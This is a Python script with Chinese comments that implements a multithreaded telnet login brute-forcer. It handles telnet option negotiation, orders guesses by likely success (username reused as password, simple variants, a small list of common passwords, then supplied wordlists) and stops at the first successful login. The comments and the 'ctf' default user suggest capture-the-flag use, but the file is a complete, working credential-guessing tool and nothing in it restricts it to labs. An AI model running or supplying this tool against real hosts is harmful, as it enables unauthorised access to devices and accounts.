#!/usr/bin/env python3
"""telnet 登录爆破器(实战模板沉淀)

用法:
  python3 telnet_brute.py -H 10.0.x.x [-p 23] --mirror                # 镜像对+同名单+小表
  python3 telnet_brute.py -H 10.0.x.x --users root,admin --passes /tmp/wl.txt
  python3 telnet_brute.py -H 10.0.x.x --users /tmp/users.txt --passes /tmp/wl.txt -t 8

要点(实战教训固化):
- 命中即停:abort 事件,首个命中后清空队列(曾因队列不停多烧 ~3 分钟)
- 候选按命中概率排序:镜像对(u==u)→ 同名变体(u+123/u*2)→ 每用户小表 → 交叉表
- IAC 协商状态机:WILL→DO,DO→WONT(NAWS→WILL+尺寸),SB 跳过
- 每连接总预算 ~15s;登录失败通常 1-2s 延迟,线程数 6-8 为宜
"""
import argparse
import re
import socket
import sys
import threading
import queue
import time

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
TIER1 = ["", "root", "admin", "password", "123456", "toor"]

def negotiate(sock, data):
    resp = b""
    i = 0
    while i < len(data):
        if data[i] == IAC and i + 2 < len(data) and data[i+1] in (WILL, WONT, DO, DONT):
            cmd, opt = data[i+1], data[i+2]
            if cmd == WILL:
                resp += bytes([IAC, DO, opt])
            elif cmd == DO:
                if opt == 31:  # NAWS
                    resp += bytes([IAC, WILL, 31]) + bytes([IAC, SB, 31, 0, 120, 0, 40, IAC, SE])
                else:
                    resp += bytes([IAC, WONT, opt])
            i += 3
        elif data[i] == IAC and i + 1 < len(data) and data[i+1] == SB:
            j = data.find(bytes([IAC, SE]), i)
            i = (j + 2) if j != -1 else len(data)
        else:
            i += 1
    if resp:
        try:
            sock.sendall(resp)
        except Exception:
            pass

def recv_until(sock, pattern, timeout=6):
    sock.settimeout(0.6)
    buf = b""
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            d = sock.recv(4096)
            if not d:
                break
            if b"\xff" in d:
                negotiate(sock, d)
            buf += re.sub(rb'\xff[\xfa-\xfe]..|\xff.', b'', d)
            if re.search(pattern, buf):
                return buf, True
        except socket.timeout:
            continue
        except Exception:
            break
    return buf, bool(re.search(pattern, buf))

def try_login(host, port, user, password):
    """True=命中 False=明确失败 None=未知(超时/异常)"""
    try:
        s = socket.socket()
        s.settimeout(10)
        s.connect((host, port))
        buf, ok = recv_until(s, rb'login:', 6)
        if not ok:
            s.close()
            return None, buf
        s.sendall(user.encode() + b"\r\n")
        buf, ok = recv_until(s, rb'Password:', 6)
        if not ok:
            s.close()
            return None, buf
        s.sendall(password.encode() + b"\r\n")
        buf, ok = recv_until(s, rb'Login incorrect|incorrect|\$ |# ', 10)
        s.close()
        if re.search(rb'Login incorrect|incorrect', buf):
            return False, buf
        if re.search(rb'(\$ |# )', buf) and len(buf) > 10:
            return True, buf
        return None, buf
    except Exception as e:
        return None, str(e).encode()

def load_list(v):
    if not v:
        return []
    if "," in v and not v.endswith(".txt"):
        return [x.strip() for x in v.split(",") if x.strip()]
    try:
        return [l.strip() for l in open(v) if l.strip()]
    except OSError:
        return [v] if v else []

def build_candidates(users, passes, mirror):
    cands, seen = [], set()
    def add(u, p):
        if (u, p) not in seen:
            seen.add((u, p))
            cands.append((u, p))
    if mirror:
        # 第一梯队:镜像对与同名变体(实测弱口令题高频命中区)
        for u in users:
            for p in (u, u + "123", u * 2, u + "@123", u.capitalize() + "123"):
                add(u, p)
        for u in users:
            for p in TIER1:
                add(u, p)
    if passes:
        for u in users:
            for p in passes:
                add(u, p)
    return cands

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-H", "--host", required=True)
    ap.add_argument("-p", "--port", type=int, default=23)
    ap.add_argument("--users", default="root,admin,ubuntu,test,guest,user,ctf,operator,debian,alpine,git,postgres,mysql,redis,nginx,tomcat,dbadmin,service")
    ap.add_argument("--passes", help="口令文件或逗号表;不填则只跑镜像+小表")
    ap.add_argument("--mirror", action="store_true", help="启用镜像对/同名变体/小表(无 --passes 时默认启用)")
    ap.add_argument("-t", "--threads", type=int, default=6)
    args = ap.parse_args()

    users = load_list(args.users)
    passes = load_list(args.passes)
    mirror = args.mirror or not passes
    cands = build_candidates(users, passes, mirror)
    if not cands:
        print("[-] 无候选"); return 1
    print(f"[*] {args.host}:{args.port} {len(cands)} 候选,{args.threads} 线程,mirror={mirror}")

    q = queue.Queue()
    for c in cands:
        q.put(c)
    abort = threading.Event()
    hits = []
    lock = threading.Lock()

    def worker():
        while not abort.is_set():
            try:
                user, pw = q.get_nowait()
            except queue.Empty:
                return
            if abort.is_set():
                q.task_done()
                return
            res, buf = try_login(args.host, args.port, user, pw)
            if res is True:
                with lock:
                    hits.append((user, pw))
                    print(f"\n[!!!] HIT user={user!r} pass={pw!r}", flush=True)
                    print(repr(buf[-300:]), flush=True)
                abort.set()          # 命中即停:通知所有线程收工
                with q.mutex:
                    items = []
                # 清空剩余队列,让其他 worker 立即退出
                try:
                    while True:
                        q.get_nowait(); q.task_done()
                except queue.Empty:
                    pass
            elif res is None:
                print(f"[?] unknown {user!r}/{pw!r}", file=sys.stderr)
            q.task_done()

    ts = [threading.Thread(target=worker, daemon=True) for _ in range(args.threads)]
    t0 = time.time()
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    print(f"[*] done in {time.time()-t0:.0f}s, hits={len(hits)}")
    return 0 if hits else 2

if __name__ == "__main__":
    sys.exit(main())
